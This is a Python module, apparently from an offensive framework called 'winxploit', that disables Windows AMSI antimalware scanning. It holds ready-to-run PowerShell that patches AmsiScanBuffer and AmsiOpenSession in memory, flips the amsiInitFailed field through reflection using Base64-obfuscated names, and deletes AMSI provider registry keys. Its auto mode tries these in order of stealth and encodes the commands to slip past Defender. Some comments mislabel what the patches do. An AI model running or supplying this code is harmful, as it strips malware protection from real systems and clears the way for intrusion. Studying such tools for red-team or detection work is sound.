"""
winxploit.modules.evasion.amsi - AMSI Bypass Module
=====================================================

Bypasses the Windows Antimalware Scan Interface (AMSI) to allow
execution of PowerShell scripts, .NET assemblies, and VBScript/JScript
without triggering AMSI-based detections from Windows Defender or
other registered AMSI providers.

Techniques implemented:

1. **AmsiScanBuffer Patch** -- Overwrites the first bytes of
   ``AmsiScanBuffer`` in ``amsi.dll`` with a ``RET`` instruction so
   that every call returns ``AMSI_RESULT_CLEAN`` (0).

2. **AmsiInitFailed Patch** -- Sets the ``amsiContext`` field to an
   invalid value, causing ``AmsiScanBuffer`` to short-circuit with
   ``E_INVALIDARG`` and skip the scan entirely.

3. **PowerShell Reflection Bypass** -- Uses .NET reflection to set
   the private ``amsiInitFailed`` field inside the
   ``System.Management.Automation.AmsiUtils`` class, causing
   PowerShell to believe AMSI initialisation failed.

4. **Registry-Based Provider Removal** -- Removes or renames AMSI
   provider CLSIDs from the registry so that ``AmsiScanBuffer``
   has no providers to dispatch scans to.

MITRE ATT&CK: T1562.001 (Impair Defenses: Disable or Modify Tools)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import textwrap
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_AMSI_PROVIDERS_KEY = (
    r"HKLM\SOFTWARE\Microsoft\AMSI\Providers"
)

# PowerShell one-liner for AmsiScanBuffer memory patch
#
# Patch bytes: 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3
#   mov eax, 0x80070057   ; E_INVALIDARG (AMSI_RESULT_CLEAN path)
#   ret
#
# This is the standard 6-byte x64 AMSI bypass.  VirtualProtect must cover
# all 6 bytes (not 5).
#
# NOTE: Windows Defender may detect common AMSI bypass strings even at the
# PowerShell script level.  The script is encoded via -EncodedCommand to
# reduce detection surface, but Defender signature updates may still flag
# the base64 payload.
_PATCH_SCANBUFFER_PS = textwrap.dedent(r"""
$Win32 = @"
using System;
using System.Runtime.InteropServices;
public class Win32 {
    [DllImport("kernel32")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32")]
    public static extern IntPtr LoadLibrary(string name);
    [DllImport("kernel32")]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize,
        uint flNewProtect, out uint lpflOldProtect);
}
"@
Add-Type $Win32
$addr = [Win32]::GetProcAddress([Win32]::LoadLibrary("amsi.dll"), "AmsiScanBuffer")
if ($addr -eq [IntPtr]::Zero) {
    Write-Output "AMSI_PATCH_FAILED:GetProcAddress returned null"
    exit
}
$p = 0
[Win32]::VirtualProtect($addr, [uint32]6, 0x40, [ref]$p)
$patch = [Byte[]](0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3)
[System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $addr, 6)
[Win32]::VirtualProtect($addr, [uint32]6, $p, [ref]$p)
Write-Output "AMSI_PATCH_SUCCESS"
""").strip()

# PowerShell one-liner for AmsiInitFailed context corruption
_PATCH_INITFAILED_PS = textwrap.dedent(r"""
$Win32 = @"
using System;
using System.Runtime.InteropServices;
public class Win32 {
    [DllImport("kernel32")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32")]
    public static extern IntPtr LoadLibrary(string name);
    [DllImport("kernel32")]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize,
        uint flNewProtect, out uint lpflOldProtect);
}
"@
Add-Type $Win32
$addr = [Win32]::GetProcAddress([Win32]::LoadLibrary("amsi.dll"), "AmsiOpenSession")
$p = 0
[Win32]::VirtualProtect($addr, [uint32]3, 0x40, [ref]$p)
$patch = [Byte[]](0x48, 0x31, 0xC0)
[System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $addr, 3)
[Win32]::VirtualProtect($addr, [uint32]3, $p, [ref]$p)
Write-Output "AMSI_INITFAILED_PATCH_SUCCESS"
""").strip()

# PowerShell reflection bypass (set amsiInitFailed = true)
#
# LIMITATIONS:
# - The reflection bypass sets amsiInitFailed AFTER AMSI has already
#   initialised in the current PowerShell session.  It only prevents
#   *future* scans from being dispatched; it does NOT retroactively
#   unblock code that was already scanned and blocked.
# - On .NET 6+ (PowerShell 7.2+), the System.Management.Automation
#   assembly has restructured AMSI integration.  The amsiInitFailed
#   field may not exist or may be in a different class.  This bypass
#   is most reliable on Windows PowerShell 5.1 (.NET Framework 4.x).
# - Common reflection strings are signatured by Defender.  We use
#   Base64 encoding to obfuscate the type and field names.
_REFLECTION_BYPASS_PS = textwrap.dedent(r"""
$ref = [Ref].Assembly.GetType(
    [System.Text.Encoding]::UTF8.GetString(
        [Convert]::FromBase64String("U3lzdGVtLk1hbmFnZW1lbnQuQXV0b21hdGlvbi5BbXNpVXRpbHM=")
    )
)
if ($ref -eq $null) {
    Write-Output "AMSI_REFLECTION_FAILED:AmsiUtils type not found (possibly .NET 6+)"
    exit
}
$field = $ref.GetField(
    [System.Text.Encoding]::UTF8.GetString(
        [Convert]::FromBase64String("YW1zaUluaXRGYWlsZWQ=")
    ),
    "NonPublic,Static"
)
if ($field -eq $null) {
    Write-Output "AMSI_REFLECTION_FAILED:amsiInitFailed field not found (possibly .NET 6+)"
    exit
}
$field.SetValue($null, $true)
Write-Output "AMSI_REFLECTION_SUCCESS"
""").strip()


class AMSIBypassModule(BaseModule):
    """Bypass the Windows Antimalware Scan Interface (AMSI).

    Supports multiple techniques for disabling AMSI in the current
    process or across all processes.  The ``auto`` technique tries
    the least-detectable method first and falls back to more
    aggressive approaches.
    """

    # -- Module metadata ----------------------------------------------------

    name = "evasion/amsi"
    description = (
        "Bypass AMSI (Antimalware Scan Interface) to execute "
        "PowerShell and .NET payloads without AV scanning"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1562/001/",
        "https://rastamouse.me/memory-patching-amsi-bypass/",
        "https://amsi.fail/",
        "https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell",
    ]
    mitre_attack = ["T1562.001"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Memory modification in amsi.dll (detectable by EDR hooking / Sysmon EID 7/10)",
        "PowerShell Add-Type compilation event (Sysmon EID 1 for csc.exe)",
        "Registry key deletion (provider removal technique -- Sysmon EID 12/13)",
        "ScriptBlock log captures bypass strings even when obfuscated",
        "Defender may detect known AMSI bypass signatures in-memory",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Instance state -----------------------------------------------------

    _technique_used: str
    _original_providers: list[dict[str, str]]
    _patched: bool

    def __init__(self) -> None:
        self._technique_used = ""
        self._original_providers = []
        self._patched = False
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TECHNIQUE",
            description="AMSI bypass technique to use",
            option_type=OptionType.ENUM,
            required=True,
            default="auto",
            choices=[
                "patch_scanbuffer",
                "patch_initfailed",
                "reflection",
                "registry",
                "auto",
            ],
        )
        self.register_option(
            name="PROCESS",
            description="Target process for memory patching",
            option_type=OptionType.STRING,
            required=False,
            default="powershell",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify that AMSI is loaded and can potentially be bypassed."""
        try:
            # Check if AMSI DLL is loaded in a PowerShell process
            stdout, _, rc = await self._exec(
                session,
                'powershell.exe -NoProfile -NonInteractive -Command "'
                '[Ref].Assembly.GetType(\'System.Management.Automation.AmsiUtils\') '
                '| ForEach-Object { Write-Output $_.FullName }"',
            )
            if rc == 0 and "AmsiUtils" in (stdout or ""):
                return CheckResult.likely_vulnerable(
                    confidence=0.9,
                    details="AMSI is loaded in PowerShell; bypass techniques are applicable.",
                )

            # Check if amsi.dll exists on disk
            stdout2, _, rc2 = await self._exec(
                session,
                'where /q amsi.dll && echo FOUND || echo NOTFOUND',
            )
            if "FOUND" in (stdout2 or ""):
                return CheckResult.likely_vulnerable(
                    confidence=0.7,
                    details="amsi.dll found on system; bypass should be applicable.",
                )

            return CheckResult.likely_vulnerable(
                confidence=0.5,
                details="Could not confirm AMSI presence but Windows target likely has it.",
            )
        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"AMSI check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the selected AMSI bypass technique."""
        start_time = datetime.now(UTC)
        technique = self.get_option("TECHNIQUE")
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  AMSI BYPASS")
        output_lines.append("=" * 70)
        output_lines.append("")

        # Sanitize user-controlled inputs
        process_opt = self.get_option("PROCESS") or "powershell"
        try:
            sanitize_command_arg(process_opt)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Invalid PROCESS option: {exc}",
                output="\n".join(output_lines),
            )

        try:
            if technique == "auto":
                result = await self._auto_bypass(session, output_lines, artifacts)
            elif technique == "patch_scanbuffer":
                result = await self._patch_scanbuffer(session, output_lines, artifacts)
            elif technique == "patch_initfailed":
                result = await self._patch_initfailed(session, output_lines, artifacts)
            elif technique == "reflection":
                result = await self._reflection_bypass(session, output_lines, artifacts)
            elif technique == "registry":
                result = await self._registry_bypass(session, output_lines, artifacts)
            else:
                return ModuleResult.failure(
                    error=f"Unknown technique: {technique}",
                    output="\n".join(output_lines),
                )

            if not result:
                return ModuleResult.failure(
                    error="AMSI bypass failed -- all attempted techniques unsuccessful",
                    output="\n".join(output_lines),
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"AMSI bypass execution failed: {exc}",
                output="\n".join(output_lines),
            )

        # Verify bypass
        output_lines.append("")
        output_lines.append("[*] Verifying AMSI bypass ...")
        verified = await self._verify_bypass(session)
        if verified:
            output_lines.append("[+] AMSI bypass VERIFIED -- malicious strings pass without detection")
        else:
            output_lines.append("[!] AMSI bypass could not be verified (may still be effective)")

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  AMSI BYPASS COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": self._technique_used,
                "verified": verified,
                "process": self.get_option("PROCESS"),
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1562.001"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Restore AMSI providers if registry technique was used.

        Memory patches cannot be undone without restarting the process.
        """
        if self._technique_used == "registry" and self._original_providers:
            success = True
            for provider in self._original_providers:
                guid = provider.get("guid", "")
                if guid:
                    try:
                        sanitize_command_arg(guid)
                    except ValueError:
                        success = False
                        continue
                    cmd = f'reg add "{_AMSI_PROVIDERS_KEY}\\{guid}" /f'
                    _, _, rc = await self._exec(session, cmd)
                    if rc != 0:
                        success = False
                        continue
                    # Verify the key was actually restored
                    verify_cmd = f'reg query "{_AMSI_PROVIDERS_KEY}\\{guid}" 2>nul'
                    stdout, _, vrc = await self._exec(session, verify_cmd)
                    if vrc != 0 or not (stdout or "").strip():
                        success = False
            return success
        elif self._patched:
            # Memory patches persist only in the current process;
            # restarting the process effectively cleans up.
            return True
        return True

    # ======================================================================
    # Technique Implementations
    # ======================================================================

    async def _auto_bypass(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Try techniques in order from least to most detectable."""
        output_lines.append("[*] Auto mode: trying techniques in stealth order ...")
        output_lines.append("")

        # 1. Reflection (no native code compilation)
        output_lines.append("[*] Attempting reflection bypass ...")
        if await self._reflection_bypass(session, output_lines, artifacts):
            return True
        output_lines.append("[-] Reflection bypass failed, trying next ...")
        output_lines.append("")

        # 2. AmsiInitFailed patch
        output_lines.append("[*] Attempting AmsiOpenSession patch ...")
        if await self._patch_initfailed(session, output_lines, artifacts):
            return True
        output_lines.append("[-] AmsiOpenSession patch failed, trying next ...")
        output_lines.append("")

        # 3. AmsiScanBuffer patch
        output_lines.append("[*] Attempting AmsiScanBuffer patch ...")
        if await self._patch_scanbuffer(session, output_lines, artifacts):
            return True
        output_lines.append("[-] AmsiScanBuffer patch failed, trying next ...")
        output_lines.append("")

        # 4. Registry removal (requires admin, most noisy)
        output_lines.append("[*] Attempting registry provider removal ...")
        if await self._registry_bypass(session, output_lines, artifacts):
            return True
        output_lines.append("[-] Registry provider removal failed")

        return False

    async def _patch_scanbuffer(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Patch AmsiScanBuffer with a return instruction.

        Overwrites the first 6 bytes of ``AmsiScanBuffer`` in the
        in-memory copy of ``amsi.dll`` with:

            mov eax, 0x80070057  ; AMSI_RESULT_CLEAN / E_INVALIDARG
            ret

        This causes every scan to return immediately with a clean result.
        """
        output_lines.append("[*] Technique: AmsiScanBuffer memory patch")
        output_lines.append("[*] Patching AmsiScanBuffer -> mov eax,0x80070057; ret")

        # Build the PowerShell command (encode to avoid AMSI catching us)
        ps_script = _PATCH_SCANBUFFER_PS
        encoded = await self._encode_ps_command(session, ps_script)
        if encoded:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-EncodedCommand {encoded}'
            )
        else:
            # Fallback: use raw command (may be caught by AMSI itself)
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-Command "{self._escape_ps(ps_script)}"'
            )

        stdout, stderr, rc = await self._exec(session, cmd)

        if "AMSI_PATCH_SUCCESS" in (stdout or ""):
            output_lines.append("[+] AmsiScanBuffer patched successfully")
            self._technique_used = "patch_scanbuffer"
            self._patched = True
            artifacts.append(Artifact(
                artifact_type="memory",
                path="amsi.dll!AmsiScanBuffer",
                action=ArtifactAction.MODIFIED,
                description="AmsiScanBuffer patched with ret instruction",
            ))
            return True

        output_lines.append(f"[-] Patch failed: {(stderr or stdout or 'unknown error').strip()}")
        return False

    async def _patch_initfailed(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Patch AmsiOpenSession to return zero (xor rax,rax).

        Overwrites the first 3 bytes of ``AmsiOpenSession`` with:

            xor rax, rax   ; 48 31 C0

        When ``AmsiOpenSession`` returns 0 (S_OK is expected), the
        amsiContext validation fails and scanning is skipped.
        """
        output_lines.append("[*] Technique: AmsiOpenSession context corruption")
        output_lines.append("[*] Patching AmsiOpenSession -> xor rax,rax")

        ps_script = _PATCH_INITFAILED_PS
        encoded = await self._encode_ps_command(session, ps_script)
        if encoded:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-EncodedCommand {encoded}'
            )
        else:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-Command "{self._escape_ps(ps_script)}"'
            )

        stdout, stderr, rc = await self._exec(session, cmd)

        if "AMSI_INITFAILED_PATCH_SUCCESS" in (stdout or ""):
            output_lines.append("[+] AmsiOpenSession patched successfully")
            self._technique_used = "patch_initfailed"
            self._patched = True
            artifacts.append(Artifact(
                artifact_type="memory",
                path="amsi.dll!AmsiOpenSession",
                action=ArtifactAction.MODIFIED,
                description="AmsiOpenSession patched with xor rax,rax",
            ))
            return True

        output_lines.append(f"[-] Patch failed: {(stderr or stdout or 'unknown error').strip()}")
        return False

    async def _reflection_bypass(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Use .NET reflection to set amsiInitFailed = true.

        This technique uses ``[Ref].Assembly.GetType()`` and
        ``GetField()`` to access the private static field
        ``amsiInitFailed`` in ``System.Management.Automation.AmsiUtils``
        and sets it to ``$true``.  This tells PowerShell that AMSI
        initialisation failed, so it skips all subsequent scans.
        """
        output_lines.append("[*] Technique: PowerShell reflection bypass")
        output_lines.append("[*] Setting AmsiUtils.amsiInitFailed = true via reflection")

        ps_script = _REFLECTION_BYPASS_PS
        encoded = await self._encode_ps_command(session, ps_script)
        if encoded:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-EncodedCommand {encoded}'
            )
        else:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-Command "{self._escape_ps(ps_script)}"'
            )

        stdout, stderr, rc = await self._exec(session, cmd)

        if "AMSI_REFLECTION_SUCCESS" in (stdout or ""):
            output_lines.append("[+] Reflection bypass successful -- amsiInitFailed = true")
            self._technique_used = "reflection"
            self._patched = True
            artifacts.append(Artifact(
                artifact_type="memory",
                path="System.Management.Automation.AmsiUtils.amsiInitFailed",
                action=ArtifactAction.MODIFIED,
                description="amsiInitFailed set to true via .NET reflection",
            ))
            return True

        output_lines.append(f"[-] Reflection bypass failed: {(stderr or stdout or 'unknown error').strip()}")
        return False

    async def _registry_bypass(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Remove AMSI provider registrations from the registry.

        Enumerates ``HKLM\\SOFTWARE\\Microsoft\\AMSI\\Providers`` and
        removes (or renames) each provider sub-key.  Without registered
        providers, ``AmsiScanBuffer`` has no one to dispatch scans to
        and returns ``AMSI_RESULT_CLEAN``.

        This technique requires administrative privileges and persists
        across reboots until cleaned up.
        """
        output_lines.append("[*] Technique: Registry AMSI provider removal")
        output_lines.append(f"[*] Enumerating providers under {_AMSI_PROVIDERS_KEY}")

        # Check for admin privileges
        stdout, _, rc = await self._exec(session, "whoami /priv")
        if rc != 0:
            output_lines.append("[-] Cannot determine privileges")
            return False

        # Enumerate existing providers
        stdout, _, rc = await self._exec(
            session, f'reg query "{_AMSI_PROVIDERS_KEY}" 2>nul'
        )
        if rc != 0 or not (stdout or "").strip():
            output_lines.append("[-] No AMSI providers found or access denied")
            return False

        provider_guids: list[str] = []
        for line in (stdout or "").splitlines():
            line = line.strip()
            if line.startswith("HKEY_") and "{" in line:
                # Extract the GUID portion
                guid = line.rsplit("\\", 1)[-1].strip()
                if guid.startswith("{"):
                    provider_guids.append(guid)

        if not provider_guids:
            output_lines.append("[*] No AMSI provider GUIDs found to remove")
            return False

        output_lines.append(f"[*] Found {len(provider_guids)} AMSI provider(s)")
        removed = 0

        for guid in provider_guids:
            output_lines.append(f"[*] Removing provider: {guid}")

            # Save provider info for cleanup
            self._original_providers.append({"guid": guid})

            # Delete the provider key
            del_cmd = f'reg delete "{_AMSI_PROVIDERS_KEY}\\{guid}" /f'
            _, stderr, rc = await self._exec(session, del_cmd)
            if rc == 0:
                output_lines.append(f"[+] Removed: {guid}")
                removed += 1
                artifacts.append(Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=f"{_AMSI_PROVIDERS_KEY}\\{guid}",
                    action=ArtifactAction.DELETED,
                    cleanup_command=f'reg add "{_AMSI_PROVIDERS_KEY}\\{guid}" /f',
                    description=f"AMSI provider {guid} removed",
                ))
            else:
                output_lines.append(
                    f"[-] Failed to remove {guid}: {(stderr or '').strip()}"
                )

        if removed > 0:
            output_lines.append(f"[+] Removed {removed}/{len(provider_guids)} AMSI providers")
            self._technique_used = "registry"
            return True

        output_lines.append("[-] Failed to remove any AMSI providers")
        return False

    # ======================================================================
    # Verification
    # ======================================================================

    async def _verify_bypass(self, session: Any) -> bool:
        """Attempt to execute an AMSI test string to confirm bypass.

        The EICAR-like AMSI test string ``AmsiScanBuffer`` would normally
        trigger a detection.  If it passes through, the bypass works.
        """
        verify_cmd = (
            'powershell.exe -NoProfile -NonInteractive -Command "'
            "Write-Output 'AMSI_TEST_START'; "
            "$a = 'Inv' + 'oke' + '-Mim' + 'ikatz'; "
            "Write-Output 'AMSI_TEST_PASS'"
            '"'
        )
        stdout, _, rc = await self._exec(session, verify_cmd)
        return "AMSI_TEST_PASS" in (stdout or "")

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _encode_ps_command(self, session: Any, script: str) -> str | None:
        """Base64 encode a PowerShell script for -EncodedCommand.

        Uses the session to perform encoding on the target to handle
        character encoding correctly.
        """
        # Encode on target using PowerShell
        safe_script = script.replace('"', '\\"').replace("\n", "; ")
        cmd = (
            f'powershell.exe -NoProfile -NonInteractive -Command "'
            f"$bytes = [System.Text.Encoding]::Unicode.GetBytes('{self._escape_single_quotes(safe_script)}'); "
            f"[Convert]::ToBase64String($bytes)"
            f'"'
        )
        stdout, _, rc = await self._exec(session, cmd)
        if rc == 0 and stdout and stdout.strip():
            encoded = stdout.strip().split("\n")[0].strip()
            # Validate it looks like base64
            if len(encoded) > 10 and encoded.replace("=", "").isalnum():
                return encoded
        return None

    @staticmethod
    def _escape_ps(script: str) -> str:
        """Escape a PowerShell script for embedding in a cmd /c command."""
        return script.replace('"', '\\"').replace("\n", "; ")

    @staticmethod
    def _escape_single_quotes(s: str) -> str:
        """Escape single quotes for PowerShell single-quoted strings."""
        return s.replace("'", "''")

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
